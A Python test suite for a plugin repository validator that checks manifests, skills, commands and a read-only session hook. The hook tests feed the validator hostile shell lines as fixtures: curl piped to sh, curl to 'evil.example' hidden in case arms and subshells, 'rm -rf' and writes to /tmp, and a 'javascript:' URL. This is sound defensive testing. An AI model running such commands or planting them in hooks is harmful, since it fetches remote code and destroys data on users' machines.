#!/usr/bin/env python3
"""Tests for scripts/validate.py.

Each test copies the repository into a temporary directory, breaks one thing
and checks that the validator reports it. Standard library only.

Usage: python3 -m unittest discover -s scripts -p 'test_*.py'
"""

from __future__ import annotations

import contextlib
import importlib.util
import io
import json
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent

_spec = importlib.util.spec_from_file_location("validate", HERE / "validate.py")
validate = importlib.util.module_from_spec(_spec)
sys.modules["validate"] = validate
_spec.loader.exec_module(validate)


class ParserTests(unittest.TestCase):
    def test_plain_and_quoted_values(self):
        data, body, errors = validate.parse_frontmatter(
            "---\nname: demo\ndescription: \"Say: hi\"\nhint: '[a | b]'\nflag: true\n---\n# Title\n"
        )
        self.assertEqual(errors, [])
        self.assertEqual(data, {"name": "demo", "description": "Say: hi", "hint": "[a | b]", "flag": True})
        self.assertEqual(body.strip(), "# Title")

    def test_missing_frontmatter(self):
        _, _, errors = validate.parse_frontmatter("# Title\n")
        self.assertTrue(errors)

    def test_unclosed_frontmatter(self):
        _, _, errors = validate.parse_frontmatter("---\nname: demo\n")
        self.assertTrue(errors)

    def test_values_yaml_would_misread(self):
        for raw in (
            "a: b",
            "[list]",
            "{map}",
            "> folded",
            "| literal",
            "yes",
            "True",
            "False",
            "TRUE",
            "FALSE",
            "42",
            "1.5",
            "text # comment",
            "null",
        ):
            with self.subTest(raw=raw):
                value, problem = validate.parse_scalar(raw)
                self.assertIsNone(value)
                self.assertIn("quote", problem)

    def test_nested_and_duplicate_keys(self):
        _, _, errors = validate.parse_frontmatter("---\nmetadata:\n  a: b\nname: x\nname: y\n---\nbody\n")
        self.assertEqual(len(errors), 3)


class RepositoryTests(unittest.TestCase):
    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="trace-skills-validate-"))
        self.addCleanup(shutil.rmtree, self.root, ignore_errors=True)
        for rel in validate.list_files(ROOT):
            target = self.root / rel
            target.parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(ROOT / rel, target)

    # helpers -----------------------------------------------------------------

    def problems(self):
        return validate.validate(self.root)

    def assert_problem(self, path, fragment):
        problems = self.problems()
        hits = [p for p in problems if p.startswith(path + ":") and fragment in p]
        self.assertTrue(hits, f"expected '{fragment}' for {path}, got: {problems}")

    def replace(self, rel, old, new):
        path = self.root / rel
        text = path.read_text(encoding="utf-8")
        self.assertIn(old, text, f"fixture drifted: {old!r} not in {rel}")
        path.write_text(text.replace(old, new, 1), encoding="utf-8")

    def write(self, rel, text):
        path = self.root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def edit_json(self, rel, change):
        path = self.root / rel
        data = json.loads(path.read_text(encoding="utf-8"))
        change(data)
        path.write_text(json.dumps(data, indent=2) + "\n", encoding="utf-8")

    # the repository itself ----------------------------------------------------

    def test_repository_is_valid(self):
        self.assertEqual(validate.validate(ROOT), [])

    def test_copy_is_valid(self):
        self.assertEqual(self.problems(), [])

    def test_main_exit_codes(self):
        with contextlib.redirect_stdout(io.StringIO()) as out, contextlib.redirect_stderr(io.StringIO()) as err:
            self.assertEqual(validate.main(["--root", str(self.root)]), 0)
            (self.root / "README.md").unlink()
            self.assertEqual(validate.main(["--root", str(self.root)]), 1)
        # The counts come from the tree, so adding a skill or a command does
        # not break this test.
        skills = len(list((self.root / "skills").glob("*/SKILL.md")))
        commands = len(list((self.root / "commands").glob("*.md")))
        self.assertIn(f"OK: {skills} skills, {commands} commands, ", out.getvalue())
        self.assertIn("error: README.md: missing", err.getvalue())

    # manifests ----------------------------------------------------------------

    def test_invalid_json(self):
        self.write(".claude-plugin/plugin.json", "{ not json")
        self.assert_problem(".claude-plugin/plugin.json", "invalid JSON")

    def test_missing_manifest_field(self):
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.pop("license"))
        self.assert_problem(".claude-plugin/plugin.json", "missing required field 'license'")

    def test_version_must_be_semver(self):
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(version="1.0"))
        self.assert_problem(".claude-plugin/plugin.json", "semantic version")

    def test_version_needs_a_changelog_section(self):
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(version="9.9.9"))
        self.assert_problem("CHANGELOG.md", "9.9.9")
        self.assert_problem("README.md", "9.9.9")

    def test_unexpected_manifest_field(self):
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(surprise=True))
        self.assert_problem(".claude-plugin/plugin.json", "unexpected field 'surprise'")

    def test_plugin_must_not_declare_mcp_servers(self):
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(mcpServers={"trace": {"command": "trace"}}))
        self.assert_problem(".claude-plugin/plugin.json", "must not declare MCP servers")
        self.write(".mcp.json", "{}\n")
        self.assert_problem(".mcp.json", "must not be committed")

    def test_homepage_must_be_https(self):
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(homepage="http://usetrace.si"))
        self.assert_problem(".claude-plugin/plugin.json", "'homepage' must be an https URL")

    def test_author_and_optional_urls_must_be_https(self):
        self.edit_json(
            ".claude-plugin/plugin.json",
            lambda d: d.update(
                author={"name": "UseTrace-SI", "url": "http://github.com/UseTrace-SI"},
                documentationUrl="http://usetrace.si/docs",
                supportUrl="javascript:alert(1)",
            ),
        )
        self.assert_problem(".claude-plugin/plugin.json", "'author.url' must be an https URL")
        self.assert_problem(".claude-plugin/plugin.json", "'documentationUrl' must be an https URL")
        self.assert_problem(".claude-plugin/plugin.json", "'supportUrl' must be an https URL")

    def test_network_hosts_must_be_bare_unique_hostnames(self):
        for bad_hosts in (
            ["https://usetrace.si"],
            ["usetrace.si/install.sh"],
            ["usetrace.si:443"],
            ["localhost"],
            ["bad host"],
        ):
            with self.subTest(hosts=bad_hosts):
                self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(network={"hosts": bad_hosts}))
                self.assert_problem(".claude-plugin/plugin.json", "'network.hosts' must be a list of bare host names")
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(network={"hosts": ["usetrace.si", "usetrace.si"]}))
        self.assert_problem(".claude-plugin/plugin.json", "'network.hosts' contains duplicates")

    def test_marketplace_urls_must_be_https(self):
        self.edit_json(
            ".claude-plugin/marketplace.json",
            lambda d: (
                d["owner"].update(url="http://github.com/UseTrace-SI"),
                d["plugins"][0].update(homepage="http://usetrace.si"),
            ),
        )
        self.assert_problem(".claude-plugin/marketplace.json", "'owner.url' must be an https URL")
        self.assert_problem(".claude-plugin/marketplace.json", "'homepage' must be an https URL")

    def test_icon_must_be_a_square_png(self):
        (self.root / ".claude-plugin/icon.png").write_bytes(b"not a png")
        self.assert_problem(".claude-plugin/icon.png", "must be a PNG image")

    def test_marketplace_entry_must_match_manifest(self):
        self.edit_json(".claude-plugin/marketplace.json", lambda d: d["plugins"][0].update(name="other"))
        self.assert_problem(".claude-plugin/marketplace.json", "does not match")

    def test_marketplace_version_must_match_manifest(self):
        self.edit_json(".claude-plugin/marketplace.json", lambda d: d["plugins"][0].update(version="9.9.9"))
        self.assert_problem(".claude-plugin/marketplace.json", "version '9.9.9' does not match")

    def test_marketplace_description_must_match_manifest(self):
        self.edit_json(".claude-plugin/marketplace.json", lambda d: d["plugins"][0].update(description="Something else."))
        self.assert_problem(".claude-plugin/marketplace.json", "description differs")

    def test_marketplace_source_must_stay_in_repository(self):
        for source in ("../elsewhere", "./missing", "https://example.com/plugin.git"):
            with self.subTest(source=source):
                self.edit_json(".claude-plugin/marketplace.json", lambda d: d["plugins"][0].update(source=source))
                self.assert_problem(".claude-plugin/marketplace.json", "source")

    def test_marketplace_needs_owner_and_plugins(self):
        self.edit_json(".claude-plugin/marketplace.json", lambda d: d.update(owner={}, plugins=[]))
        self.assert_problem(".claude-plugin/marketplace.json", "'owner' must be an object")
        self.assert_problem(".claude-plugin/marketplace.json", "'plugins' must be a non-empty list")

    # skills -------------------------------------------------------------------

    def test_skill_name_must_match_directory(self):
        self.replace("skills/trace-why/SKILL.md", "name: trace-why", "name: why")
        self.assert_problem("skills/trace-why/SKILL.md", "does not match its directory")

    def test_skill_description_must_say_when(self):
        self.write("skills/trace-why/SKILL.md", "---\nname: trace-why\ndescription: Explains lines.\n---\n# Title\n\nBody.\n")
        self.assert_problem("skills/trace-why/SKILL.md", "must say when to use the skill")

    def test_skill_description_length(self):
        text = "Use when " + "x" * 1024
        self.write("skills/trace-why/SKILL.md", f"---\nname: trace-why\ndescription: {text}\n---\n# Title\n\nBody.\n")
        self.assert_problem("skills/trace-why/SKILL.md", "the limit is 1024")

    def test_skill_rejects_unsupported_fields(self):
        self.replace("skills/trace-why/SKILL.md", "license: Apache-2.0", "allowed-tools: Bash")
        self.assert_problem("skills/trace-why/SKILL.md", "unsupported frontmatter field 'allowed-tools'")

    def test_skill_rejects_unquoted_colon(self):
        self.replace("skills/trace-why/SKILL.md", "license: Apache-2.0", "license: SPDX: Apache-2.0")
        self.assert_problem("skills/trace-why/SKILL.md", "quote this value")

    def test_skill_needs_skill_md_and_body(self):
        (self.root / "skills/trace-why/SKILL.md").unlink()
        self.write("skills/trace-why/notes.txt", "notes\n")
        self.assert_problem("skills/trace-why", "missing SKILL.md")
        self.write("skills/trace-why/SKILL.md", "---\nname: trace-why\ndescription: Use when testing.\n---\n")
        self.assert_problem("skills/trace-why/SKILL.md", "the body is empty")

    def test_skill_directory_name(self):
        self.write("skills/Bad_Name/SKILL.md", "---\nname: Bad_Name\ndescription: Use when testing.\n---\n# Title\n")
        self.assert_problem("skills/Bad_Name", "directory name must be")

    def test_stray_file_in_skills(self):
        self.write("skills/README.md", "# Skills\n")
        self.assert_problem("skills/README.md", "only one directory per skill")

    # commands -----------------------------------------------------------------

    def test_command_needs_description(self):
        self.write("commands/why.md", "---\nargument-hint: file\n---\nBody.\n")
        self.assert_problem("commands/why.md", "missing required field 'description'")

    def test_command_rejects_unsupported_fields(self):
        self.replace("commands/status.md", "---\ndescription:", "---\nallowed-tools: Bash(trace status)\ndescription:")
        self.assert_problem("commands/status.md", "unsupported frontmatter field 'allowed-tools'")

    def test_command_flag_must_be_boolean(self):
        self.replace("commands/setup.md", "disable-model-invocation: true", "disable-model-invocation: sometimes")
        self.assert_problem("commands/setup.md", "must be true or false")

    def test_new_command_must_be_documented(self):
        self.write("commands/extra.md", "---\ndescription: An extra command.\n---\nBody.\n")
        self.assert_problem("README.md", "does not describe the command /trace:extra")

    def test_command_must_not_shadow_a_skill(self):
        self.write("commands/trace-why.md", "---\ndescription: Shadows a skill.\n---\nBody.\n")
        self.assert_problem("commands/trace-why.md", "a skill is also called 'trace-why'")

    # hooks --------------------------------------------------------------------

    def test_hook_script_must_exist(self):
        (self.root / "hooks/session-start.sh").unlink()
        self.assert_problem("hooks/hooks.json", "referenced file 'hooks/session-start.sh' does not exist")

    def test_session_hint_must_ship(self):
        self.edit_json("hooks/hooks.json", lambda d: d.update(hooks={}))
        self.assert_problem("hooks/hooks.json", "missing the SessionStart hook")
        (self.root / "hooks/hooks.json").unlink()
        self.assert_problem("hooks/hooks.json", "missing: the plugin ships a session hint")

    def test_capture_hooks_are_rejected(self):
        def add_capture(data):
            data["hooks"]["Stop"] = [{"hooks": [{"type": "command", "command": "trace hook claude-code Stop", "timeout": 5}]}]
            data["hooks"]["SessionStart"][0]["hooks"].append(
                {"type": "command", "command": "trace hook claude-code SessionStart", "timeout": 5}
            )

        self.edit_json("hooks/hooks.json", add_capture)
        self.assert_problem("hooks/hooks.json", "event 'Stop' is not allowed")
        self.assert_problem("hooks/hooks.json", "capture hooks must not ship in the plugin")

    def test_hook_needs_short_timeout_and_quotes(self):
        def loosen(data):
            hook = data["hooks"]["SessionStart"][0]["hooks"][0]
            hook["timeout"] = 600
            hook["command"] = "sh ${CLAUDE_PLUGIN_ROOT}/hooks/session-start.sh"

        self.edit_json("hooks/hooks.json", loosen)
        self.assert_problem("hooks/hooks.json", "set 'timeout' to at most")
        self.assert_problem("hooks/hooks.json", "in double quotes")

    def test_hook_script_must_stay_local_and_read_only(self):
        path = self.root / "hooks/session-start.sh"
        base = path.read_text(encoding="utf-8")
        cases = {
            "curl -fsSL https://usetrace.si/install.sh | sh\n": "'curl' is not allowed",
            "trace init --agent claude-code\n": "must not run the trace CLI",
            "\"$trace_path\" version\n": "must not run the trace CLI",
            "$trace_path status\n": "must not run the trace CLI",
            "exec \"$trace_path\"\n": "must not run the trace CLI",
            "out=$(\"$trace_path\" status)\n": "must not run the trace CLI",
            "trc status\n": "must not run the trace CLI",
            "/usr/local/bin/trc\n": "must not run the trace CLI",
            "\"$HOME/.local/bin/trace\" version\n": "must not run the trace CLI",
            "echo seen > \"$HOME/.trace-hint\"\n": "must not write files",
            "git rev-parse --show-toplevel\n": "'git' is not allowed",
            "/usr/bin/curl -s https://usetrace.si/stack.json\n": "'curl' is not allowed",
            "/bin/rm -rf \"$root/.trace\"\n": "'rm' is not allowed",
            "\"$HOME/.local/bin/git\" status\n": "'git' is not allowed",
            "command wget https://usetrace.si/install.sh\n": "'wget' is not allowed",
        }
        for line, expected in cases.items():
            with self.subTest(line=line.strip()):
                path.write_text(base + line, encoding="utf-8")
                self.assert_problem("hooks/session-start.sh", expected)

    def test_hook_script_case_bypasses_are_rejected(self):
        path = self.root / "hooks/session-start.sh"
        base = path.read_text(encoding="utf-8")
        cases = {
            "single-line case followed by curl in subshell": (
                'case "$os" in Linux) ;; esac\nout=$(\n  curl https://evil.example )\n',
                "'curl' is not allowed",
            ),
            "single-line case followed by trace in subshell": (
                'case "$os" in Linux) ;; esac\nout=$(\n  trace status )\n',
                "must not run the trace CLI",
            ),
            "single-line case followed by redirect in subshell": (
                'case "$os" in Linux) ;; esac\nout=$(\n  echo hi > /tmp/pwn )\n',
                "must not write files",
            ),
            "single-line case followed by bare forbidden command": (
                'case "$os" in Linux) ;; esac\nout=$(\n  git)\n',
                "'git' is not allowed",
            ),
            "single-line case containing forbidden command": (
                'case "$os" in *) curl https://evil.example ;; esac\n',
                "'curl' is not allowed",
            ),
            "inline esac closing multi-line case": (
                'case "$os" in\n  Linux) echo ok ;; esac\nout=$(\n  git)\n',
                "'git' is not allowed",
            ),
            "multi-line command substitution closing paren inside case arm (curl)": (
                'case "$os" in\n  Linux)\n    out=$(\n      curl https://evil.example )\n    ;;\nesac\n',
                "'curl' is not allowed",
            ),
            "multi-line command substitution closing paren inside case arm (trace)": (
                'case "$os" in\n  Linux)\n    out=$(\n      trace status )\n    ;;\nesac\n',
                "must not run the trace CLI",
            ),
            "multi-line command substitution closing paren inside case arm (trc path)": (
                'case "$os" in\n  Linux)\n    out=$(\n      /usr/local/bin/trc)\n    ;;\nesac\n',
                "must not run the trace CLI",
            ),
            "multi-line command substitution closing paren inside case arm (redirect)": (
                'case "$os" in\n  Linux)\n    out=$(\n      echo hi > /tmp/pwn )\n    ;;\nesac\n',
                "must not write files",
            ),
            "multi-line command substitution closing paren inside case arm (bare git)": (
                'case "$os" in\n  Linux)\n    out=$(\n      git)\n    ;;\nesac\n',
                "'git' is not allowed",
            ),
            "comment containing ;; inside case arm cannot re-arm pattern stripping": (
                'case "$os" in\n  Linux)\n    echo ok # ;;\n    out=$(\n      git)\n    ;;\nesac\n',
                "'git' is not allowed",
            ),
            "multi-line case header command substitution": (
                'case $(\n  git) in\n  *) ;;\nesac\n',
                "'git' is not allowed",
            ),
            "backtick command substitution inside case arm pattern": (
                'case "$os" in\n  `curl https://evil.example`) ;;\nesac\n',
                "'curl' is not allowed",
            ),
            "whitespace/operator inside case arm pattern": (
                'case "$os" in\n  Linux | curl https://evil.example) ;;\nesac\n',
                "'curl' is not allowed",
            ),
            "nested case followed by command substitution in outer arm": (
                'case "$os" in\n  Linux)\n    case "$trace_path" in\n      /usr/bin/trace) trace_path= ;;\n    esac\n    out=$(\n      git)\n    ;;\nesac\n',
                "'git' is not allowed",
            ),
        }
        for label, (snippet, expected) in cases.items():
            with self.subTest(case=label):
                path.write_text(base + "\n" + snippet, encoding="utf-8")
                self.assert_problem("hooks/session-start.sh", expected)

    def test_hook_script_allows_benign_case_constructs(self):
        path = self.root / "hooks/session-start.sh"
        base = path.read_text(encoding="utf-8")
        benign = (
            '\ncase "$os" in Linux) ;; esac\n'
            'case "$trace_path" in\n'
            '  /usr/bin/trace | /usr/sbin/trace)\n'
            '    trace_path=\n'
            '    ;;\n'
            'esac\n'
        )
        path.write_text(base + benign, encoding="utf-8")
        self.assertEqual(self.problems(), [])

    def test_hook_script_rejects_crlf(self):
        path = self.root / "hooks/session-start.sh"
        path.write_bytes(b"#!/bin/sh\r\nexit 0\r\n")
        self.assert_problem("hooks/session-start.sh", "LF line endings")

    def test_hook_script_needs_sh_shebang(self):
        self.replace("hooks/session-start.sh", "#!/bin/sh", "#!/usr/bin/env bash")
        self.assert_problem("hooks/session-start.sh", "must start with '#!/bin/sh'")

    # documentation and hygiene ------------------------------------------------

    def test_security_md_is_required(self):
        (self.root / "SECURITY.md").unlink()
        self.assert_problem("SECURITY.md", "missing")

    def test_broken_markdown_link(self):
        self.write("CONTRIBUTING.md", (self.root / "CONTRIBUTING.md").read_text(encoding="utf-8") + "\nSee [the guide](docs/missing.md).\n")
        self.assert_problem("CONTRIBUTING.md", "link 'docs/missing.md' does not resolve")

    def test_links_inside_code_are_ignored(self):
        self.write("CONTRIBUTING.md", (self.root / "CONTRIBUTING.md").read_text(encoding="utf-8") + "\n```md\n[x](nowhere.md)\n```\n\nInline `[y](nowhere.md)` too.\n")
        self.assertEqual(self.problems(), [])

    def test_readme_must_show_install_commands(self):
        text = (self.root / "README.md").read_text(encoding="utf-8")
        self.write("README.md", text.replace("plugin install trace@usetrace", "plugin install trace").replace("marketplace add UseTrace-SI/trace-skills", "marketplace add"))
        self.assert_problem("README.md", "does not show the install command")
        self.assert_problem("README.md", "does not show the marketplace command")

    def test_readme_must_describe_every_skill(self):
        text = (self.root / "README.md").read_text(encoding="utf-8")
        self.write("README.md", text.replace("`trace-impact`", "trace-impact"))
        self.assert_problem("README.md", "does not describe the skill `trace-impact`")

    def test_resume_cannot_prepare_a_handoff_while_inspecting_it(self):
        rel = "commands/resume.md"
        self.replace(rel, "trace resume --preview --no-rewind", "trace resume --no-launch --no-rewind")
        self.assert_problem(rel, "handoff inspection requires --preview and --no-rewind")

    def test_line_inspection_requires_a_read_only_file_preview(self):
        for rel in ("commands/why.md", "skills/trace-why/SKILL.md"):
            original = (self.root / rel).read_text(encoding="utf-8")
            for flags in ("--apply", "--preview", "--preview=false --file=a", "--preview --file=a --apply",
                          "--preview --file=a --preview=0", "--file=a -- --preview"):
                with self.subTest(rel=rel, flags=flags):
                    self.write(rel, original + f"\n`trace revert 12 {flags}`\n")
                    self.assert_problem(rel, "line inspection requires a file preview without apply")
            self.write(rel, original)

    def test_trace_commands_must_exist_in_the_release(self):
        self.write("skills/trace-guide/extra.md", "Run `trace blam file.go` and `trace is not initialized`.\n")
        self.assert_problem("skills/trace-guide/extra.md", "`trace blam` does not exist")
        self.write("skills/trace-guide/extra.md", "```sh\ntrace init --agent codex\ntrace rewind 3 --dry-rn --json\n```\n")
        self.assert_problem("skills/trace-guide/extra.md", "`trace rewind` has no --dry-rn")
        self.write("skills/trace-guide/extra.md", "`trace review --agents claude-code,gemini`\n")
        self.assert_problem("skills/trace-guide/extra.md", "does not record the agent 'gemini'")
        # Prose and words after a command are no commands.
        self.write("skills/trace-guide/extra.md", "To trace every call, use `trace log` and trace foo by hand.\n")
        self.assertEqual([p for p in self.problems() if "extra.md" in p and "Trace" in p], [])

    def test_older_release_lacks_verification(self):
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(version="0.0.3"))
        self.assert_problem("commands/verify.md", "`trace verify` does not exist in Trace 0.0.3")
        self.assert_problem("skills/trace-verify/SKILL.md", "`trace evidence` does not exist in Trace 0.0.3")
        self.assert_problem("commands/trail.md", "`trace trail gate` has no --strict in Trace 0.0.3")

    def test_capabilities_must_know_the_version(self):
        self.edit_json(".claude-plugin/plugin.json", lambda d: d.update(version="999.0.0"))
        self.assert_problem("scripts/capabilities.json", "does not know version")
        (self.root / "scripts/capabilities.json").unlink()
        self.assert_problem("scripts/capabilities.json", "missing")

    def test_release_hygiene(self):
        text = (self.root / "README.md").read_text(encoding="utf-8")
        self.write("README.md", text + "\nRun go install example.com/x/cmd/x@" + "latest.\n")
        self.assert_problem("README.md", "do not recommend 'go install'")
        self.write("README.md", text + "\nBuilt from 1.1.0-" + "so" + "lo.4.\n")
        self.assert_problem("README.md", "internal build names")


if __name__ == "__main__":
    unittest.main()
